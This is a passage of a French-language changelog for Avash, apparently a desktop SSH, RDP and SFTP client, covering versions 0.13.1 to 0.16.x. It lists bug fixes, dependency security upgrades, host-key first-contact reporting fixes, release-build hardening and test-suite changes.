- **Annuler la demande de mot de passe ne fige plus l'onglet** : il se dit
  fermé et Entrée relance la connexion. Deux demandes à la suite attendent
  leur tour au lieu que la seconde annule la première (et change d'hôte sous
  les doigts de l'utilisateur) (FI-11).
- **Diagnostic Windows** : « Pageant présent » s'affichait sur tout poste sans
  agent ; la sonde cherche désormais la fenêtre de Pageant ou son tube (WI-7).
- **Import MobaXterm sous Windows** : `_CurrentDrive_` suit le lecteur du
  fichier lu (MobaXterm portable sur `D:` ou une clé), et un fichier écrit dans
  la page ANSI n'est plus ignoré sans un mot (WI-16).
- **Journal des commandes** : la forme des frappes (longueur d'un mot de passe
  tapé à `sudo` comprise) n'est plus retenue pour le diagnostic quand le
  journal est coupé (SE-8).

- **Les binaires publiés ne sont plus construits sur un cache que d'autres
  workflows écrivent.** Trouvé par l'audit du 27 novembre 2026 (SE-1) : le job
  `build` de la publication restaurait `./target`, `rdp-sidecar/target` et
  `~/.cargo` par Swatinem/rust-cache, dont la clé tient à l'identifiant du
  job ; le job `build` de la CI, homonyme et sur la même image, écrivait à
  chaque poussée sur `main` l'entrée que la publication Linux reprenait. Tout
  code de ce job (serveurs de test, outils d'audit, ESLint, vitest) pouvait
  ainsi atteindre le binaire signé, et `cargo install tauri-cli` ne
  réinstallait pas un outil déjà présent dans `~/.cargo/bin` restauré. La
  publication (et l'installeur d'essai Windows) construit désormais à froid,
  sans cache Rust ni npm, avec un tauri-cli installé dans son propre dossier
  et appelé par ce chemin. Garde : `scripts/tests/release-construit-sans-cache.sh`.
- **La commande de vérification de provenance impose le workflow qui a
  signé.** Audit du 27 novembre 2026 (SE-3) : `gh attestation verify --repo`
  seul n'imposait que le dépôt, et une attestation hors ligne signée par
  n'importe quel workflow du dépôt passait. Les README, `SECURITY.md` et les
  notes de chaque release donnent désormais `--signer-workflow` sur
  `release.yml`, `--source-ref` sur le tag et `--deny-self-hosted-runners`.

### Retiré

- `e2e/mesures/` et `wdio.mesures.conf.js`, remplacés par le banc ;
  `scripts/mesures-front.sh` lance désormais le banc (jeu rapide).

## [0.16.1] - 2026-11-27

### Corrigé

- **Sous Linux, les terminaux retrouvent leur police à chasse fixe et leurs
  couleurs.** Signalé par le mainteneur sur l'AppImage : le texte des sessions
  SSH s'affichait dans la police proportionnelle de l'interface, colonnes
  décalées, art ASCII et cadres cassés, couleurs du thème absentes. Depuis la
  0.14.2, les terminaux passent au rendu DOM sous Linux (compositing de
  WebKitGTK coupé) ; ce rendu met sa police, ses tailles et ses couleurs dans
  des éléments `<style>` que la politique de sécurité de la page refusait :
  Tauri y ajoute un nonce, et un nonce fait ignorer `'unsafe-inline'`. Le
  rendu WebGL de Windows dessine sur un canevas et n'était pas touché. La
  politique reste telle quelle : le CSS que xterm.js génère est recopié dans
  des feuilles construites, que la CSP ne restreint pas
  (`web/styles-xterm.ts`). Un scénario bout en bout vérifie désormais la
  police et la chasse fixe du terminal.

## [0.16.0] - 2026-11-26

### Ajouté

- **Une fenêtre « Paramètres »**, ouverte par la roue crantée en haut de la
  barre latérale (ou « Paramètres… » dans la palette). Demandée par le
  mainteneur : les réglages n'existaient qu'en bascules de la palette
  (`Ctrl+K`). Elle les réunit par section, avec de vraies cases : langue,
  thème, confirmation avant de fermer un onglet, sonde au démarrage ; taille
  du texte et `Ctrl+C`/`Ctrl+V` pour les terminaux ; presse-papiers et son des
  bureaux distants ; journal des commandes et sa durée de conservation. Chaque
  contrôle fait ce que fait sa bascule de palette, qui reste. La taille du
  texte est désormais retenue d'un lancement à l'autre.
- **`Ctrl+C` et `Ctrl+V` copient et collent dans un terminal, comme dans
  Windows Terminal.** Signalé par le mainteneur : sous Windows, ils ne
  copiaient ni ne collaient en SSH. `Ctrl+C` copie quand du texte est
  sélectionné, et sinon interrompt la commande comme avant ; `Ctrl+V` colle,
  par le même chemin que `Ctrl+Maj+V`. Actif d'office sous Windows ; sous
  Linux et macOS, où `Ctrl+V` sert au shell et à vim, il s'active dans les
  paramètres. `Ctrl+Maj+C` et `Ctrl+Maj+V` marchent partout, comme avant.
  Les trois copies passent désormais par le presse-papiers natif (plugin de
  Tauri), comme le collage.

### Corrigé

- **Windows : aucune connexion RDP n'aboutissait sur un poste sans le
  « Visual C++ Redistributable ».** Signalé par le mainteneur (« je n'arrive
  pas à me connecter en RDP sur un xrdp Debian depuis Windows »). Le processus
  RDP, `avash-rdp.exe`, importait `VCRUNTIME140.dll`, que seul ce paquet de
  Microsoft installe ; sur un Windows neuf, il mourait au lancement, avant
  même de joindre le serveur, alors qu'`avash.exe` démarrait normalement (il
  lie ce runtime statiquement). Reproduit sur une machine virtuelle Windows 11
  neuve contre un xrdp Debian 12, puis vérifié : une fois le runtime présent,
  la même connexion arrive à l'écran d'ouverture de session d'xrdp. Le
  processus RDP lie désormais ce runtime comme `avash.exe` (seul l'UCRT,
  composant de Windows, reste dynamique), et la chaîne Windows refuse tout
  binaire livré qui en dépendrait (`scripts/verifier-runtime-windows.ps1`).

- **Terminal SSH : un collage arrivait parfois en double, et le terminal
  perdait le focus.** Signalé par le mainteneur. `Ctrl+Maj+V` lisait le
  presse-papiers et collait, mais laissait aussi le navigateur faire son propre
  collage : sous Windows, WebView2 y voit « coller en texte brut », et
  l'interception de ce collage natif collait le texte une seconde fois.
  L'action par défaut est désormais empêchée, et le presse-papiers se lit par
  le plugin de Tauri, un seul chemin sur les trois systèmes. « Coller » du
  menu du clic droit passe par la même lecture : il ne faisait rien sous
  Linux, où WebKitGTK refuse `navigator.clipboard.readText`. Et le terminal
  reprend le focus après un collage, fait ou refusé à la confirmation, comme
  après « Copier », « Tout sélectionner » et « Effacer l'écran » du menu :
  le clic sur l'entrée le lui ôtait, et la frappe suivante n'allait nulle
  part.

### Performance

- **Bureau distant RemoteFX : deux fois et demie plus d'images par seconde.**
  Sur un bureau plein écran (1920×1080) qui change à chaque image, comme une
  vidéo, Avash plafonnait à 10 images par seconde : le processus RDP décodait
  tout sur un seul cœur, saturé, et passait plus de la moitié de son temps à
  lire le flux compressé bit par bit (mesuré par `perf`). Deux changements
  dans nos copies d'IronRDP : un lecteur de bits par mots pour l'entropie
  RLGR, deux fois plus rapide sur une tuile dense, et le décodage des tuiles
  réparti entre les cœurs, par lots bornés. Le banc passe à 25 images par
  seconde. Ce chemin sert à xrdp (RemoteFX) comme à Windows Server (RemoteFX
  progressif, même entropie). Le nouveau décodeur rend exactement les mêmes
  pixels et les mêmes erreurs que l'ancien, vérifié par des tests et par une
  cible de fuzz qui compare les deux ; elle a trouvé deux débordements
  d'entier de l'original sur un flux hostile, sans effet sur le binaire
  publié, désormais traités explicitement. Voir `rdp-sidecar/vendor/README.md`.

### Interne

- **Banc d'affichage du bureau distant.** Le serveur RDP de test prend
  `--mire <hz>` (une image plein écran neuve à chaque tic), et
  `e2e/mesures/rdp.spec.js` relève sur la vraie application les images par
  seconde, le débit, l'aller-retour jusqu'à la page et le processeur de chaque
  processus.
- **La suite bout en bout ne s'ouvre plus sur le bureau de l'utilisateur.**
  Une session qui hérite de `WAYLAND_DISPLAY` faisait ouvrir la fenêtre
  pilotée sur l'écran réel, où les gestes simulés n'aboutissent jamais : les
  scénarios tombaient sur le délai de 60 s. Le bac à sable recrée aussi son
  `~/.cache`, où le pilote NVIDIA garde ses shaders compilés : les mesures de
  démarrage décrivaient un premier lancement à chaque fois.

## [0.15.0] - 2026-11-25

### Ajouté

- **Journal des commandes passées en SSH**, coupé par défaut. Demandé par le
  mainteneur pour garder une trace de ce qui a été fait sur les serveurs.
  Avash note la ligne de commande telle qu'elle était à l'écran quand elle est
  partie, complétion et rappel d'historique compris, avec l'heure, la
  connexion et sa cible ; jamais les frappes, donc jamais un mot de passe tapé
  à une invite (`sudo`, `passwd`, `read` sans écho), qui ne s'affiche pas. Les
  marqueurs OSC 133 du shell distant, quand il les envoie, rendent le relevé
  exact et ajoutent le code de retour. Rien n'est noté en plein écran (`vim`,
  `less`), ni une ligne qui commence par une espace. Les secrets écrits dans
  une commande (`PGPASSWORD=…`, `--password=…`, `mysql -p…`, `curl -u`,
  `Authorization:`, mot de passe d'une URL) sont masqués avant l'écriture. Il
  s'allume à la palette (`Ctrl+K`), une connexion peut en être exclue ou être
  seule journalisée par son menu, et un repère sur l'onglet dit qu'il tourne.
  La fenêtre « Journal des commandes » cherche par connexion, date ou
  commande, exporte en texte et règle la conservation (90 jours par défaut).
  Fichiers d'un jour en 0600 dans `<config>/avash/journal-commandes/`. Voir
  SECURITY.md, « Le journal des commandes ».

## [0.14.3] - 2026-11-24

### Corrigé

- **Bureau RDP : `Ctrl+V` collait parfois l'ancien contenu du presse-papiers.**
  Signalé depuis Windows 11 vers un Windows Server 2012 R2. Le presse-papiers
  du poste n'était annoncé au bureau distant que sur un clic dans le bureau :
  on copiait dans une autre application, on revenait dans Avash sans cliquer
  (Alt+Tab, barre des tâches), et `Ctrl+V` collait ce que le serveur avait
  déjà, ou rien. Une touche de collage (`Ctrl+V`, `Maj+Inser`) tapée dans le
  bureau est désormais un geste au même titre que le clic : Avash annonce
  d'abord le texte du poste, lui laisse 150 ms, puis envoie la touche. Les
  frappes qui suivent attendent derrière elle, dans l'ordre. Le processus RDP
  annonce ce texte au serveur avant de traiter la frappe suivante, au lieu de
  s'en remettre au découpage du réseau. Le partage reste révocable et ne
  s'exerce que dans la session active.
- **Bureau RDP : le texte copié sur le bureau distant pouvait ne jamais
  arriver dans le presse-papiers du poste, sans un mot.** Sous Windows, une
  seule application à la fois peut ouvrir le presse-papiers, et la
  bibliothèque qui y accède n'insistait que 25 ms quand une autre le tenait
  (historique du presse-papiers, gestionnaire de mots de passe, outil de
  synchronisation). Avash réessaie désormais pendant 300 ms, en lecture comme
  en écriture, et dit quand l'écriture échoue malgré tout au lieu de l'avaler.

## [0.14.2] - 2026-11-23

### Sécurité

- **`cookie` passe en 0.18.3** (RUSTSEC-2026-0594, publié le 23 novembre
  2026 : les nonces des cookies privés peuvent se répéter dans un processus
  qui se duplique). La bibliothèque vient avec Tauri ; Avash ne pose aucun
  cookie privé et ne se duplique pas, la montée ferme l'alerte.

### Corrigé

- **Sous Linux, la frappe dans un terminal pouvait mettre une à trois secondes
  à s'afficher.** Vu sur un portable à deux cartes graphiques (Intel Iris Xe
  et RTX 40, KDE Wayland), alors que le champ de filtre et le reste de
  l'interface répondaient tout de suite. Avash coupe le compositing accéléré
  de WebKitGTK (pour le redimensionnement de la fenêtre), et le terminal était
  malgré tout dessiné par la carte graphique : chaque image devait alors être
  relue du GPU vers la mémoire centrale. Tant que le compositing est coupé,
  le terminal est maintenant dessiné comme le reste de la fenêtre, sans le
  GPU. Lancer Avash avec `WEBKIT_DISABLE_COMPOSITING_MODE=0` rétablit le
  compositing et le rendu par le GPU. Windows et macOS ne changent pas.

### Modifié

- **`ironrdp-tls` passe en 0.3.0 et `x509-cert` en 0.3 dans le processus RDP.**
  Le comportement ne change pas : la couche TLS accepte toujours le certificat
  présenté, et c'est l'épinglage au premier contact d'Avash qui le juge, avant
  l'envoi du moindre identifiant. La validation contre les autorités du
  système, nouvelle dans cette version d'`ironrdp-tls`, n'est pas activée :
  un serveur RDP présente presque toujours un certificat auto-signé.

## [0.14.1] - 2026-11-22

### Sécurité

- **La barre d'état de sécurité pouvait dire « clé d'hôte connue » lors d'un
  vrai premier contact.** La clé d'un serveur s'écrit dans `known_hosts`
  pendant l'échange de clés, avant l'authentification. Il suffisait qu'une
  première tentative échoue ensuite (la clé ne suffit pas et un mot de passe
  est demandé, mot de passe erroné, délai) pour que la tentative suivante
  trouve la clé déjà enregistrée et l'affiche comme connue : le premier
  contact, le seul moment où une interception passe inaperçue, n'était alors
  jamais signalé. Même effet après une commande, un tunnel ou un déploiement
  de clé, qui apprennent la clé sans rien montrer. Une clé apprise pendant
  l'exécution reste désormais « premier contact » jusqu'à ce qu'une session
  l'ait montrée. La vérification des clés elle-même n'était pas en cause : une
  clé changée a toujours été refusée. Cette mémoire est aussi tenue sur disque
  (`premiers-contacts`, dans le répertoire de configuration d'Avash) : fermer
  l'application après une tentative ratée ne fait pas passer la clé pour
  connue au lancement suivant. Trouvé par la relecture de sécurité du
  22 novembre 2026.
- **Le premier contact avec un rebond est signalé.** Chaque maillon d'un
  `ProxyJump` vérifiait sa clé, mais seul l'état de la cible remontait : un
  rebond vu pour la première fois derrière une cible connue laissait la barre
  sur « clé d'hôte connue ». La barre nomme maintenant le rebond dont la clé
  vient d'être apprise.
- La barre n'affiche « clé d'hôte connue » que si le cœur l'a dit : un état
  absent ne passe plus pour connu. À la reconnexion, elle ne montre plus un
  instant l'empreinte de la poignée de main précédente. L'infobulle de
  l'empreinte la donne en entier, pour la comparer même dans une fenêtre
  étroite.
### Validation

- **Tous les verrous du dépôt sont audités.** `cargo audit` ne regardait que
  l'espace de travail et le processus RDP ; les serveurs de test, les cibles de
  fuzzing et les verrous autonomes des paquets portés ne l'étaient par
  personne, et le Scorecard de l'OpenSSF y comptait quarante-cinq avis. Rien de
  publié n'était touché. Ces verrous sont mis à jour (il n'y reste que
  l'exception `rsa`, déjà justifiée pour le processus RDP), le serveur RDP de
  test passe par le connecteur porté sans carte à puce, et
  `scripts/audit-verrous-de-test.sh` les audite dans `./check.sh` et dans les
  deux chaînes d'intégration.
- **Alertes d'analyse de code triées.** 124 alertes CodeQL ouvertes depuis
  septembre sont classées avec leur justification : 122 dans du code de test
  (valeurs factices, harnais), 2 sur le chemin TLS hérité, voulu, qui épingle
  le certificat par empreinte.

### Corrigé

- **Les frappes partaient au shell derrière une fenêtre ouverte.** Une fenêtre
  ouverte par-dessus un terminal sans lui prendre le focus (la liste des
  enregistrements, par exemple) laissait passer les frappes au shell qu'elle
  recouvrait, Échap compris : la fenêtre ne se fermait pas et ce qu'on tapait
  s'exécutait sans se voir. Tant qu'une fenêtre ou la palette est ouverte, le
  terminal n'envoie plus rien et Échap ferme la fenêtre. Trouvé par un scénario
  bout en bout qui échouait une fois de temps en temps en intégration, selon
  l'instant où le focus revenait au terminal.
- **L'AppImage ne s'ouvrait pas sur certaines machines sous Wayland.** « Could
  not create default EGL display: EGL_BAD_PARAMETER. Aborting... », puis rien :
  l'AppImage embarque une `libwayland-client` plus vieille que le pilote
  graphique Mesa du système, qui refuse alors de créer son écran. Signalé sur
  un portable Intel et NVIDIA sous CachyOS avec la 0.14.0, reproduit en forçant
  le pilote EGL de Mesa. Lancée depuis une AppImage, l'application se relance
  maintenant une fois avec la bibliothèque du système préchargée, ce qui
  revient au contournement `LD_PRELOAD=/usr/lib/libwayland-client.so.0`.
- **Fenêtre entièrement grise avec le pilote NVIDIA sur X11.** Le paquet natif
  lancé dans une session X11, ou par XWayland, restait vide (« Failed to create
  GBM buffer ») : le rendu DMABUF de WebKitGTK n'y alloue pas ses tampons.
  Avash le coupe dans ce seul cas (pilote NVIDIA et GTK sur X11) ; en Wayland
  natif, rien ne change. `WEBKIT_DISABLE_DMABUF_RENDERER` posé à la main garde
  la priorité.

## [0.14.0] - 2026-11-22

### Ajouté

- **Barre d'état de sécurité d'une session SSH.** Sous le terminal, une ligne
  dit ce que la poignée de main a réellement établi : clé d'hôte connue, ou
  **premier contact** (clé apprise à l'instant, que personne n'a comparée à une
  référence, signalé en ambre) ; algorithme et empreinte SHA-256 de la clé du
  serveur ; échange de clés, chiffrement et code d'intégrité négociés ;
  méthode d'authentification qui a abouti. Rien n'est déduit de la
  configuration : le cœur relève ces valeurs pendant l'échange
  (`AvashSession::securite`) et l'interface les affiche sans les interpréter
  comme du HTML.

### Modifié

- **Nouvelle identité, « Encre et menthe ».** Le logo devient « le A curseur » :
  le A d'Avash, dont la barre est le curseur plein d'un terminal. Deux formes
  seulement, lisibles à 16 px, là où l'écusson doré (bouclier, serveurs,
  circuit, cadenas) devenait une tache dans la barre de titre et jurait avec
  l'interface. L'accent passe du violet au vert menthe sur les deux thèmes,
  terminal compris ; la marque de l'interface prend la couleur du texte et de
  l'accent, donc suit le thème. Jeu d'icônes régénéré par `scripts/icones.sh`,
  qui n'existait pas.
- L'accueil met en tête ce qu'on vient y chercher : la marque en petit, le
  titre, puis la reprise des onglets de la dernière fois en carte d'accent,
  avant les actions (elle était sous les boutons, derrière un logo de 208 px).
- Le bas de la barre latérale garde « Connexion directe » en toutes lettres
  et range clés, tunnels, snippets et import en quatre icônes sur une ligne,
  nommées au survol et pour les lecteurs d'écran.
- Titres et marque en Space Grotesk, embarquée (13 Ko, SIL OFL 1.1) : Avash
  ne fait toujours aucune requête réseau pour s'afficher.
- Vitrine, captures du README et aperçu social aux nouvelles couleurs ;
  l'aperçu social a désormais sa source (`scripts/apercu-social.sh`).
- **README et captures refaits.** Les deux README présentent la barre d'état de
  sécurité et les deux thèmes, corrigent la taille annoncée (un installeur
  d'une dizaine de mégaoctets, pas « une vingtaine » pour l'application) et la
  version minimale de Rust (1.98). Toutes les captures et la démonstration
  animée sont reprises sur la 0.14.0, avec une vue de l'accueil en thème
  clair ; le bureau distant est un Windows 11 d'évaluation en machine
  virtuelle. La démonstration ne prend plus d'image avant le nettoyage de
  l'écran : la bannière du shell de connexion du poste s'y serait retrouvée.
  `scripts/captures-readme.sh` accepte `CAPTURES_RDP_PORT` et un
  `CAPTURES_RDP_MDP` déjà posé, pour une machine de test au mot de passe
  public.

### Sécurité

- **Le lecteur YAML abandonné est remplacé.** `rdp.yaml`, `tunnels.yaml`,
  `snippets.yaml` et `folders.yaml` passaient par `serde_yaml`, que son auteur
  a déclaré abandonné en mars 2024 et qui s'adosse à `unsafe-libyaml`, une
  traduction mécanique du C sans mainteneur. Ils passent par `serde-saphyr`,
  maintenu, écrit en Rust sans aucun `unsafe` (`forbid(unsafe_code)`, lecteur
  compris) et qui borne ce qu'un fichier peut lui faire allouer : une bombe
  d'alias est refusée au lieu d'être développée. Contrepartie pesée : dix
  paquets entrent pour deux qui sortent, tous lus (auteurs, dépôts, absence de
  code natif) avant d'être admis.
  Les fichiers déjà sur le disque se relisent à l'identique : un essai
  différentiel a fait écrire l'ancienne bibliothèque et lire la nouvelle, et
  l'inverse, sur des bureaux, des tunnels et quatre-vingts chaînes piégeuses
  (`yes`, `~`, `012`, `a: b`, sauts de ligne, caractères de contrôle) ; ce que
  l'ancienne écrivait est gardé en témoin dans `crates/avash/tests/donnees` et
  relu à chaque commit. Une seule divergence, bornée par un test : une valeur
  ancienne contenant un séparateur de ligne Unicode (U+2028 ou U+2029, par
  exemple collé depuis un traitement de texte) gagne deux espaces après lui à
  la première relecture, une seule fois. Une dixième cible de fuzzing,
  `yaml_config`, exerce le nouveau lecteur et l'aller-retour lecture-écriture.

### Validation

- **Le contrôle complet rejoué, trois gardes réparés.** Le hook de commit ne
  joue qu'une partie de `./check.sh` ; le contrôle entier, relancé après la
  0.13.3, a montré trois écarts. Le garde des avis d'audit s'arrêtait sans un
  mot dès que `deny.toml` n'ignorait plus aucun avis (un `grep` sans
  correspondance sous `pipefail`), c'est-à-dire exactement dans l'état visé.
  Les trois `overrides` de la suite bout en bout posés sous WebdriverIO 9
  (`deepmerge-ts`, `serialize-javascript`, `@puppeteer/browsers`) n'avaient
  plus d'objet, WebdriverIO 10 exigeant de lui-même les versions saines : ils
  sont retirés, sans changement du verrou, et le garde surveille maintenant
  qu'ils ne reviennent pas et que le verrou reste propre. Le total des tests
  annoncé avait une unité de retard sur la somme de son tableau.
- **Suite bout en bout : ports réservés, échecs lisibles.** Les ports fixes des
  serveurs de test tombent dans la plage que Linux attribue aux connexions
  sortantes ; l'un d'eux, pris au mauvais moment, donnait « port pas prêt à
  temps » en intégration. La chaîne les réserve, et les scénarios VNC et
  d'enregistrement citent désormais le journal du serveur ou la fin du
  fichier quand ils échouent.

## [0.13.3] - 2026-11-22

### Sécurité

- **russh 0.65.3** (depuis la 0.63.3 ; vingt-deux alertes ouvertes au
  21 novembre 2026). Côté client, celui d'Avash : un serveur ne peut plus
  faire accepter une clé d'hôte et une signature d'un autre algorithme que
  celui négocié (GHSA-66vf-xq4p-pg7q), ni faire grossir la mémoire sans borne
  avant l'authentification par des `USERAUTH_FAILURE` répétés
  (GHSA-ppq4-8rhp-9xrq) ou des paquets `EXT_INFO` (GHSA-4p9f-7p9m-5vfg), ni
  figer un canal en annonçant une taille de paquet nulle
  (GHSA-fw5c-8223-6h42) ; `kex_done` n'est plus appelé avant la vérification
  de la clé d'hôte (GHSA-9264-jvgf-6w2f). Les avis sur le serveur d'agent de
  russh ne touchent pas Avash, qui n'en embarque pas. Le serveur SSH de test
  suit la nouvelle signature de `auth_publickey`.
- **L'exception Marvin n'existe plus pour l'application.** russh 0.65 apporte
  `rsa` 0.10.0, première version corrigée de RUSTSEC-2023-0071 (récupération
  de clé par mesure de temps) : la prise en charge RSA, gardée jusqu'ici
  malgré l'avis pour ne pas perdre les serveurs à clé d'hôte RSA et les clés
  `id_rsa`, ne coûte plus rien. L'avis est retiré de `.cargo/audit.toml` et de
  `deny.toml` ; il reste accepté pour le seul processus de bureau distant, où
  `rsa` vérifie des signatures X.509 sans clé privée.
- **russh-sftp 4** (depuis la 2.4). La bibliothèque lit et écrit désormais en
  avance, seize requêtes en vol par fichier ; Avash la règle sur une requête à
  la fois, parce que son parallélisme par bandes et sa reprise (carte des
  bandes reçues, point de contrôle des envois) reposent sur ce qui est
  réellement acquitté. La taille des écritures reste celle qu'annonce le
  serveur. Les poignées de fichier sont des octets opaques, plus des chaînes.
- **Le bureau distant n'embarque plus la carte à puce.** L'ouverture de
  session RDP par carte à puce, qu'Avash n'emploie pas, faisait entrer
  `heapless` 0.7.17 dans le processus de bureau distant ; neuf avis « unsound »
  l'ont visé le 18 novembre 2026 (RUSTSEC-2026-0574 à 0582). Cette voie est
  retirée du connecteur porté : `heapless`, `winscard`, `cryptoki` et
  `iso7816` quittent l'arbre.
- **pageant 0.2.5** (Windows) : tampon de trame non borné sur une longueur
  annoncée par le pair (GHSA-662x-8wvj-2276).
- **zip 9.8.1** (dépendance de la mise à jour automatique, depuis la 4.6.1) :
  différentiel d'analyse entre en-têtes, bits SUID/SGID conservés et liens
  symboliques sortant de la destination à l'extraction (RUSTSEC-2026-0367 et
  suivants).
- **rustls-webpki 0.103.17 et webpki-root-certs 1.0.12** : les intermédiaires
  emSign retirés de la confiance ne sont plus acceptés (RUSTSEC-2026-0382 et
  0383).
- **rustls 0.23.46** (RUSTSEC-2026-0346 à 0349, publiés le 14 octobre 2026 :
  `Debug` des valeurs de session client qui exposait des secrets TLS, données
  envoyées au serveur externe après un refus ECH, décompression Brotli de
  certificat jusqu'à 1 Gio avant authentification, ServerHello non
  authentifié qui ramenait les connexions suivantes à un échange de clés
  classique), dans l'application, où il sert à la mise à jour automatique, et
  dans le processus de bureau distant. Les serveurs de test suivent.

### Corrigé

- Accessibilité : la pastille de version de la barre latérale garde son texte
  visible (« v0.13.3 ») comme nom accessible, l'action « Vérifier les mises à
  jour » passant en description. Un `aria-label` remplaçait ce texte, si bien
  qu'une commande vocale nommant ce qui est écrit ne trouvait pas le bouton
  (WCAG 2.5.3). Vu par l'audit axe de la suite bout en bout à la montée
  d'axe-core 4.14.
- Un bureau distant coupé ou fermé n'essaie plus de se redimensionner : les
  minuteurs de redimensionnement (attente pendant le glissé, rejeu après la
  connexion, filet de 3 s) survivaient à la session et relisaient la taille
  d'un onglet mort. Vu en CI le 12 octobre 2026, où le rejeu partait après la
  fin d'un fichier de test Vitest.

### Validation

- La chaîne ne suit plus `ubuntu-latest` : passée à la 26.04 début novembre
  2026, l'image n'avait plus le paquet `webkit2gtk-driver`, et le workflow
  Qualité tombait à l'installation depuis le 9 novembre. Les jobs de
  construction, de test et de publication sont épinglés sur `ubuntu-24.04`.
- Rust 1.98 est déclaré comme version minimale : c'est celle de l'extension
  de Flathub, le canal le plus en retrait, vérifiée par une compilation
  complète. La chaîne, passée à Rust 1.100, refusait sept écritures
  `map(…).unwrap_or_default()` que son clippy veut en `map_or_default`.
- Le serveur WebDriver embarqué (Windows, macOS) reste en 1.5.0 : la 1.5.1
  réécrit l'émulation du clavier et fait échouer Maj+Tab dans une boîte de
  dialogue, ce qu'un essai sur Linux par le même serveur a reproduit.
- Front : stylelint 18 (la règle `declaration-block-single-line-max-declarations`,
  que la configuration coupait, n'existe plus) et jsdom 31. TypeScript reste
  en 6 : typescript-eslint n'accepte pas encore la 7.
- Suite bout en bout sur WebdriverIO 10 et son service de comparaison visuelle
  11 ; `minimatch` et `glob` y sont forcés sur des versions corrigées
  (GHSA-g3hv-75wg-m249, GHSA-3g3m-2fjr-6pw4). `npm audit` ne rapporte plus rien,
  ni pour le front ni pour la suite.
- Le scénario bout en bout des tunnels ne perd plus ses clics sous Windows :
  la liste est reconstruite toutes les 1,5 s, et trouver la ligne puis
  cliquer en deux commandes WebDriver laissait le clic tomber sur un bouton
  déjà retiré, ce que le serveur WebDriver embarqué taisait (« le tunnel ne
  s'est pas arrêté », suppression jamais faite au nettoyage, vus en CI le
  16 octobre 2026). `cliquerDansLigne` trouve la ligne et clique dans une
  seule exécution dans la page.
- La mesure de couverture ne tombe plus sur un profil abîmé : quand le pilote
  WebDriver tue l'application pendant la réécriture de son profil, le
  `.profraw` reste tronqué, et llvm-profdata refusait toute la fusion après
  une suite bout en bout verte (workflow qualité du 16 octobre 2026).
  `scripts/ecarter-profils-abimes.sh` met de côté, avant le rapport, les
  profils refusés pris un à un. Garde `scripts/tests/ecarter-profils-abimes.sh`.
- Les exécutions CI et Sécurité de `main` ne sont plus annulées par la poussée
  suivante : GitHub compte une exécution annulée comme un échec, et le badge
  CI affichait « failing » sans qu'aucun test ait échoué. Les PR gardent
  l'annulation.
- Dependabot regroupe les trois étapes de codeql-action, qui doivent rester à
  la même version, et les paquets `@wdio/*` de la suite bout en bout, qui se
  mettaient en conflit sur leur verrou commun. Garde
  `scripts/tests/ci-main-et-groupes-dependabot.sh`.

## [0.13.2] - 2026-10-06

### Sécurité

- **Une clé d'hôte apprise ne se perd plus quand on en oublie une autre au même
  moment.** Oublier une clé lisait `known_hosts`, le filtrait puis le
  remplaçait : une clé apprise entre-temps (premier contact dans un autre
  onglet) disparaissait. Comme le premier contact mémorise sans rien demander,
  l'hôte redevenait inconnu, et une interception à la connexion suivante serait
  passée inaperçue. L'apprentissage et l'oubli prennent désormais le même
  verrou. Le test qui fait courir les deux perdait 64 à 81 clés sur 150 ; il
  n'en perd plus aucune. C'était aussi la cause du test d'intégration instable
  `un_rebond_a_cle_changee_garde_le_marqueur_sous_le_format_alterne`, dont les
  écritures passent maintenant par le même verrou.
- **rustls 0.23.45** (RUSTSEC-2026-0285 : messages de poignée de main TLS 1.3
  acceptés d'un niveau de chiffrement à l'autre), dans l'application, où il
  sert à la mise à jour automatique, et dans le processus de bureau distant.
- **cryptoki 0.12.1** dans le processus de bureau distant (RUSTSEC-2026-0286 :
  lecture hors limites en décodant `CKA_ALLOWED_MECHANISMS` d'un jeton PKCS#11).
- Dépendances de développement du front et de la suite bout en bout remontées
  (`npm audit fix`). Reste braces (GHSA-vfj7-8cjw-p6xm), sans aucune version
  corrigée, qui n'arrive que par stylelint, mocha et chokidar, jamais livrés :
  il est accepté et justifié dans `scripts/npm-audit-acceptes.txt`, jumeau de
  `.cargo/audit.toml`. `scripts/npm-audit.sh` n'écarte un paquet que s'il n'est
  vulnérable que par des avis acceptés, propagation comprise ; un autre avis
  sur le même chemin compte toujours (garde étendue).

### Validation

- gitleaks 8.24.3 → 8.30.1 dans les audits de sécurité et de publication : la
  8.24.3 n'appliquait pas l'allowlist au jeton de test du processus de bureau
  distant et rougissait chaque passage hebdomadaire depuis le 14 septembre.
- Clippy de Rust 1.99 (`assert_is_empty`) : les 20 assertions de vacuité des
  tests comparent désormais à une liste vide, pour que l'échec affiche le
  contenu inattendu.
- Le test de la langue du bouton de confirmation vide le focus différé (30 ms)
  d'`askConfirm` avant de finir : sur un exécuteur de CI, jsdom pouvait être
  démonté avant, et le minuteur levait « document is not defined » (vu sur la
  PR Dependabot #51).
- codeql-action 4.37.9 → 4.38.2, ses trois étapes ensemble (`init`,
  `analyze`, `upload-sarif`) : Dependabot les proposait séparément (#37, #39,
  #40), et `init` et `analyze` à des versions différentes faisaient échouer
  CodeQL.

## [0.13.1] - 2026-09-14

### Corrigé

- **Un enregistrement asciicast se voit de nouveau sur le disque dès son
  démarrage.** Depuis la 0.13.0, l'enregistreur vide son tampon au rythme des
  messages du terminal plutôt qu'à chaque ligne : l'en-tête et l'état initial
  de l'écran restaient en mémoire jusqu'à la première sortie. Le fichier final
  était complet, mais un enregistrement lancé sur un écran calme paraissait
  vide, et une fermeture brutale avant toute sortie perdait l'état initial. Le
  démarrage vide désormais le tampon. Trouvé le jour même par la suite bout en
  bout, sous Windows comme sous Linux.

### Validation

- Après la première exécution de la 0.13.0 sur les trois systèmes : le module
  de tests réseau de l'interface est réservé à Unix, comme la fonctionnalité de
  test du cœur qu'il utilise ; la mesure de trames de la conformité passe le
  mot de passe sur l'entrée standard ; deux imports inutilisés sous Windows
  sont retirés.
- Trois scénarios de bout en bout mesuraient mal. L'attente d'un bureau
  connecté se contentait d'une session SSH déjà vivante ; la fermeture du
  panneau SFTP était jugée à sa visibilité plutôt qu'à sa classe `open` ; le
  serveur WebDriver embarqué ne sait pas produire le caractère de contrôle de
  Ctrl+B, dont seul le routage est vérifié sur ce chemin.
- **`unwrap` et `expect` sont refusés en production, pour de bon.** L'audit du
  12 septembre les avait retirés et annonçait le lint `unwrap_used` bloquant,
  sans l'avoir déclaré : cinq `expect` restaient (le choix d'un alias libre à
  l'import, le script de construction Windows, trois dans la réception de
  fichiers du bureau distant). Ils sont réécrits sans panique possible, les
  lints `unwrap_used` et `expect_used` sont déclarés pour l'espace de travail et
